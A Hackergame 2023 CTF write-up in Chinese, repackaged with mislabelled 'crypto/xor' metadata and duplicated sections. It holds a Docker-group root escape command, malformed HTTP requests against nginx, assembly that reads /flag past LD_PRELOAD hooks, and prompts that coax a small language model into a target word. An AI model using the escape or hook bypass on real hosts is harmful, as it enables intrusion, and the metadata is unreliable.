# henry y

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14152521D8BE37C3`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/henry_y/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/henry_y/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** Unknown
**Difficulty:** 

## Description

同步更新在我的博客 一如既往的好玩，有趣，享受！ 开赛的时候还在cncc会场，回来之后本来想安心补作业的，但终究没忍住玩了一天多把最前面的几道题做了，后面发现作业补不完还quit了一天半把作业都补完了再来继续hackergame启动（标准结局，感觉就是开始做就停不下来了） 在看到题目有趣的题面时会心一笑，搜索相关内容，收获知识，最终用这些知识获取flag，这一系列过程带来的流畅的正反馈我想便是hackergame让人如此沉迷的原因，同时也一圆我小时候想当黑客的幻想。 翻了一下去年我写的wp，发现是1050pts，459/2747，今年变成了4600pts，58/2386，感觉读了一年书还是有长足的进步的。至少混进了前100名中！（上榜了！——） 不过今年的数学题是真难啊... 因为是写一道题就写一个题的解法，所以这里是按照做出来的顺序排列的，和真实题目难度可能略有差别。

## Concept

同步更新在我的博客 一如既往的好玩，有趣，享受！ 开赛的时候还在cncc会场，回来之后本来想安心补作业的，但终究没忍住玩了一天多把最前面的几道题做了，后面发现作业补不完还quit了一天半把作业都补完了再来继续hackergame启动（标准结局，感觉就是开始做就停不下来了） 在看到题目有趣的题面时会心一笑，搜索相关内容，收获知识，最终用这些知识获取flag，这一系列过程带来的流畅的正反馈我想便是hackergame让人如此沉迷的原因，同时也一圆我小时候想当黑客的幻想。 翻了一下去年我写的wp，发现是1050pts，459/2747，今年变成了4600pts，58/2386，感觉读了一年书还是有长足的进步的。至少混进了前100名中！（上榜了！——） 不过今年的数学题是真难啊... 因为是写一道题就写一个题的解法，所以这里是按照做出来的顺序排列的，和真实题目难度可能略有差别。

## Objective

Reproduce the documented solution for henry y and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- JSON $\in$ YAML
- Docker for Everyone
- HTTP 集邮册

## Tools

curl, python, file, git, docker

## Phases

### analysis: 组委会模拟器

什么音游模拟器，一定有人可以ap罢！ <REDACTED_FLAG> 随便点点看f12 - network发现有4个api，checktoken，getmessages，deletemessage还有getflag 然后需要是连续的所以用request的session功能。 唯一的坑点是传输的data id需要是json格式的，我用dict格式他给我报token错误。。我对着token错误排查好久没排查出来问题，然后把data换成json格式反而就行了。 另外一个注意点是他要在3s内撤回消息所以用time.time()测一下时间就好啦~

```python
import requests
import json
import re
import time

url = "http://{target_ip}:10021/"

MessageUrl = url + "api/getMessages"
DeleteUrl = url + "api/deleteMessage"
FlagUrl = url + "api/getflag"
token = <REDACTED_SECRET>"

headers = {
    'Content-Type': 'application/json'
}
TokenUrl = url + "api/checkToken?token=" + token
#print(TokenUrl)
session = requests.Session()

r = session.get(TokenUrl)
r = session.post(MessageUrl)
data = json.loads(r.text)["messages"]
#print(data)
id = 0
begin = time.time()

for msg in data :
    #print(msg["text"])
    t = {
        "id" : id
    }
    match = re.search(r'hack\[[a-z]*\]', msg["text"])
    if bool(match) == True :
        while time.time() - begin - msg["delay"] < 1 :
            pass
        r = session.post(url=DeleteUrl,headers=headers,data=json.dumps(t))
        print(r.text)
    id = id + 1

r = session.post(FlagUrl)
print(r.text)
print(json.loads(r.text))
```

### analysis: JSON $\in$ YAML

<REDACTED_FLAG> <REDACTED_FLAG> 当搜索引擎题做了） 1.1 https://stackoverflow.com/questions/21584985/what-valid-json-files-are-not-valid-yaml-1-1-files 找到一个解释的蛮好的StackOverflow回答。 1.2 JSON 和 YAML 都旨在成为人类可读的数据交换格式。但是，JSON 和 YAML 具有不同的优先级。JSON 最重要的设计目标是简单性和通用性。因此，JSON 的生成和解析都很简单，但代价是降低了人类可读性。它还使用最低公分母信息模型，确保任何 JSON 数据都可以通过每个现代编程环境轻松处理。 相比之下，YAML 最重要的设计目标是人类可读性和支持 任意序列化本机数据结构。因此，YAML 允许生成极其可读的文件，但生成和解析更加复杂。此外，YAML 超越了最低公分母数据类型，在不同编程环境之间跨越时需要更复杂

**Expected:** {"key":123e999}
...
{"key":"1","key":"2"}

### analysis: Docker for Everyone

关键词：Docker用户组提权 事实证明不要随便给人加到用户组里面..挺危险的（ 用户创建一个docker容器后，容器内默认是root账户，于是可以利用原容器再创建一个容器，并将主机映射到新容器中的mnt上，这样就可以在新的docker中作为root为所欲为了。

Documented artifact:
alpine:/dev/shm$ groups
hg wheel audio video netdev docker
alpine:/dev/shm$ docker images
REPOSITORY   TAG       IMAGE ID       CREATED        SIZE
alpine       latest    187eae39ad94   2 months ago   5.54MB
alpine:/dev/shm$ docker run -v /:/mnt --rm -it 187eae39ad94 chroot /mnt sh
/ # ls
bin         flag        media       root        swap        var
boot        home        mnt         run         sys
dev         lib         opt         sbin        tmp
etc         lost+found  proc        srv         usr
/ # cat flag
<REDACTED_FLAG>
/ #

### analysis: HTTP 集邮册

<REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG> 没学过计网，现学现写（但最后发现结局是现场问GPT能不能构造） 获取第二个 flag 需要让 nginx 返回首行无状态码的响应（不计入收集的状态码中）； 我也不知道怎么回事就过了这part...好怪... 我猜可能是因为我忘记打空格了所以不带HTTP版本..（测试了一下GET /abc \r\n也可以获得无状态码的响应） 获取状态码 200：正常访问 404：找不到资源 405：客户端请求中的方法被禁止 400：客户端请求的语法错误，服务器无法理解 414：请求url过长 LONG_PARAMS那里随便填点乱码copy多放几遍就触发414了。 304：请求的资源没有更改 注意两个换行就结束报文了..

```bash
curl http://baidu.com
```

**Expected:** GET /abcHTTP/1.1 \r\n
...
GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
PUT / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
GET /index.html HTTP/1.1\r\n
Host: example.com\r\n
If-Modified-Since: Tue, 15 Aug 2023 17:04:04 GMT\r\n\r\n
...
GET /index.html HTTP/9.9\r\n
Host: example.com\r\n\r\n
...
GET /index.html HTTP/1.1\r\n
Host: yournginxserver.com\r\n
If-Match: "67890"\r\n\r\n

### analysis: HTTP 集邮册 (command 2)

<REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG> 没学过计网，现学现写（但最后发现结局是现场问GPT能不能构造） 获取第二个 flag 需要让 nginx 返回首行无状态码的响应（不计入收集的状态码中）； 我也不知道怎么回事就过了这part...好怪... 我猜可能是因为我忘记打空格了所以不带HTTP版本..（测试了一下GET /abc \r\n也可以获得无状态码的响应） 获取状态码 200：正常访问 404：找不到资源 405：客户端请求中的方法被禁止 400：客户端请求的语法错误，服务器无法理解 414：请求url过长 LONG_PARAMS那里随便填点乱码copy多放几遍就触发414了。 304：请求的资源没有更改 注意两个换行就结束报文了..

Documented artifact:
GET /?query=LONG_PARAMS HTTP/1.1\r\n
Host: example.com\r\n\r\n

**Expected:** GET /abcHTTP/1.1 \r\n
...
GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
PUT / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
GET /index.html HTTP/1.1\r\n
Host: example.com\r\n
If-Modified-Since: Tue, 15 Aug 2023 17:04:04 GMT\r\n\r\n
...
GET /index.html HTTP/9.9\r\n
Host: example.com\r\n\r\n
...
GET /index.html HTTP/1.1\r\n
Host: yournginxserver.com\r\n
If-Match: "67890"\r\n\r\n

### analysis: HTTP 集邮册 (command 3)

<REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG> 没学过计网，现学现写（但最后发现结局是现场问GPT能不能构造） 获取第二个 flag 需要让 nginx 返回首行无状态码的响应（不计入收集的状态码中）； 我也不知道怎么回事就过了这part...好怪... 我猜可能是因为我忘记打空格了所以不带HTTP版本..（测试了一下GET /abc \r\n也可以获得无状态码的响应） 获取状态码 200：正常访问 404：找不到资源 405：客户端请求中的方法被禁止 400：客户端请求的语法错误，服务器无法理解 414：请求url过长 LONG_PARAMS那里随便填点乱码copy多放几遍就触发414了。 304：请求的资源没有更改 注意两个换行就结束报文了..

Documented artifact:
POST / HTTP/1.1 \r\n
Host: example.com \r\n
Content-Type: application/x-www-form-urlencoded \r\n
Content-Length: 13000000000 \r\n
key=value&foo=bar\r\n\r\n

**Expected:** GET /abcHTTP/1.1 \r\n
...
GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
PUT / HTTP/1.1\r\n
Host: example.com\r\n\r\n
...
GET /index.html HTTP/1.1\r\n
Host: example.com\r\n
If-Modified-Since: Tue, 15 Aug 2023 17:04:04 GMT\r\n\r\n
...
GET /index.html HTTP/9.9\r\n
Host: example.com\r\n\r\n
...
GET /index.html HTTP/1.1\r\n
Host: yournginxserver.com\r\n
If-Match: "67890"\r\n\r\n

### analysis: 小型大语言模型星球

<REDACTED_FLAG> <REDACTED_FLAG> you are smart 看起来是故事性的bot，尝试给他一个语境，于是解决 Accepted 我也不知道为什么就出了... 我尝试了各种做法，比如重复accepted 5~7次就一定会有accepted出现在语句里 然后试图删减，找accepted的子串等等，都失败了。 然后试了下accepted?也不行 接下来尝试了一下reject和job，invite(invitation)等和accept有关系的名词(反义词等) 也失败了（同时还尝试了诸如!reject和~reject什么的） 然后继续尝试accept相关的东西，打了个accept*就莫名其妙出了（） ai真是玄虚（） hackergame 不会，在词表里看到了hacker和game，但是想不出来怎么拼接（瘫 牛牛更是不知道这词表里都没有的玩意要怎么生成出来

**Expected:** lily ask mom: "is i smart?"
...
accept*

### analysis: 流式星球

<REDACTED_FLAG> 一开始以为每帧都随机删掉了一些字节，感觉几乎不可能做出来，但是后来发现是我缩进看错了... 用010 Editor打开看了一下，还是有明显的分界的，但是也不好区分哪个是正确的边界。 再思考了一下，其实只需要确定删除的offset还有帧的宽度就好，高度和帧数都可以不用管，所以可以暴力枚举 （因为高度不同相当于长截屏的不同长度，我只需要第一帧来帮我确定参数） 写了个代码枚举一下，然后跑出来750张左右图片 迅速一张张过去就好，然后可以确定427*1000+offset93是答案 弄出来的图片长这样。 所以再写一份代码把mp4弄出来就好。直接转mp4播放失败了，所以干脆也随便定个高度然后逐帧导出自己翻就可以翻到flag了。

```python
from PIL import Image

def bytes_to_png_save(data, width, height, filename):
    # 创建一个RGB模式的图像
    img = Image.frombytes('RGB', (width, height), data)
    img.save(filename, 'PNG')

f = open("video.bin", "rb")
video_data = f.read()
f.close()
alllength = len(video_data)
print(alllength)

# Define a folder path to save the generated images (you can change this as needed)
folder_path = "images/"
for j in range(1, 100):
    alllength = alllength + 1
    for i in range(1, 1000):
        if alllength % (i) == 0:
            filename = f"{folder_path}image_{i}x1000+offset{j}.png"
            bytes_to_png_save(video_data[:i * 3000], i, 1000, filename)
```

### analysis: 流式星球 (command 2)

<REDACTED_FLAG> 一开始以为每帧都随机删掉了一些字节，感觉几乎不可能做出来，但是后来发现是我缩进看错了... 用010 Editor打开看了一下，还是有明显的分界的，但是也不好区分哪个是正确的边界。 再思考了一下，其实只需要确定删除的offset还有帧的宽度就好，高度和帧数都可以不用管，所以可以暴力枚举 （因为高度不同相当于长截屏的不同长度，我只需要第一帧来帮我确定参数） 写了个代码枚举一下，然后跑出来750张左右图片 迅速一张张过去就好，然后可以确定427*1000+offset93是答案 弄出来的图片长这样。 所以再写一份代码把mp4弄出来就好。直接转mp4播放失败了，所以干脆也随便定个高度然后逐帧导出自己翻就可以翻到flag了。

```python
from PIL import Image

def bytes_to_png_save(data, width, height, filename):
    # 创建一个RGB模式的图像
    img = Image.frombytes('RGB', (width, height), data)
    img.save(filename, 'PNG')

f = open("video.bin", "rb")
video_data = f.read()
f.close()
alllength = len(video_data) + 93
print(alllength)
width = 427
height = 800
print(width, height, alllength)
# Define a folder path to save the generated images (you can change this as needed)
folder_path = "images/"

frame_size = width * height * 3  # Size of each frame in bytes
num_frames = alllength // frame_size  # Number of frames in the byte stream
print(num_frames)

# Extract each frame from the byte stream and save as PNG
for i in range(0,num_frames):
    frame_data = video_data[i*frame_size:(i+1)*frame_size]
    filename = f"{folder_path}frame_{i}.png"
    bytes_to_png_save(frame_data, width, height, filename)
```

### flag_recovery: 为什么要打开/flag

<REDACTED_FLAG> rust那个大概率没能力写，先写写cpp的 题目是用了LD_PRELOAD的.so库来覆写一些常见的可攻击的危险函数，所以我只要写个cpp可以访问然后编译出来交上去就行了。 先试了一下触发fakeflag 查了一下资料，本来想通过strstr大小写敏感来绕过的，但是flag也是不太行，它大小写敏感。 第二天早上睡醒想直接写汇编读取，让GPT写了一下然后就过了（） 使用 编译得到可执行文件即可 但是rust的用这个也搞不到，好像是直接hook掉系统调用了。赛后看看writeup，挺好奇怎么还能绕过的

Documented artifact:
stdout (标准输出，前 8192 个字节):
I'll
not
let
you
open
/flag
again!

### flag_recovery: 为什么要打开/flag (command 2)

<REDACTED_FLAG> rust那个大概率没能力写，先写写cpp的 题目是用了LD_PRELOAD的.so库来覆写一些常见的可攻击的危险函数，所以我只要写个cpp可以访问然后编译出来交上去就行了。 先试了一下触发fakeflag 查了一下资料，本来想通过strstr大小写敏感来绕过的，但是flag也是不太行，它大小写敏感。 第二天早上睡醒想直接写汇编读取，让GPT写了一下然后就过了（） 使用 编译得到可执行文件即可 但是rust的用这个也搞不到，好像是直接hook掉系统调用了。赛后看看writeup，挺好奇怎么还能绕过的

Documented artifact:
.section .data
filename:  .string "/flag"
fd:        .quad 0
buf:       .space 100

.section .text
.globl _start
_start:

    # 使用open系统调用打开文件
    mov $2, %rax          # syscall: sys_open
    mov $filename, %rdi   # const char *filename
    mov $0, %rsi          # int flags (O_RDONLY)
    syscall
    mov %rax, %rdi        # file descriptor
    mov %rax, fd          # store the file descriptor

    # 使用read系统调用读取文件
    mov $0, %rax          # syscall: sys_read
    mov fd, %rdi          # int fd
    mov $buf, %rsi        # char *buf
    mov $100, %rdx        # size_t count
    syscall

    # 检查读取的字节数
    cmp $0, %rax          # if read returned 0, end of file
    je .close_file

    # 使用write系统调用将内容写入stdout
    mov $1, %rax          # syscall: sys_write
    mov $1, %rdi          # file descriptor for stdout
    mov $buf, %rsi        # buffer to write
    syscall

.close_file:
    # 使用close系统调用关闭文件
    mov $3, %rax          # syscall: sys_close
    mov fd, %rdi          # file descriptor to close
    syscall

    # 使用exit系统调用退出程序
    mov $60, %rax         # syscall: sys_exit
    xor %rdi, %rdi        # exit status
    syscall

### flag_recovery: 为什么要打开/flag (command 3)

<REDACTED_FLAG> rust那个大概率没能力写，先写写cpp的 题目是用了LD_PRELOAD的.so库来覆写一些常见的可攻击的危险函数，所以我只要写个cpp可以访问然后编译出来交上去就行了。 先试了一下触发fakeflag 查了一下资料，本来想通过strstr大小写敏感来绕过的，但是flag也是不太行，它大小写敏感。 第二天早上睡醒想直接写汇编读取，让GPT写了一下然后就过了（） 使用 编译得到可执行文件即可 但是rust的用这个也搞不到，好像是直接hook掉系统调用了。赛后看看writeup，挺好奇怎么还能绕过的

```bash
as readflag.s -o readflag.o
ld readflag.o -o readflag
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/henry_y/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/henry_y/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
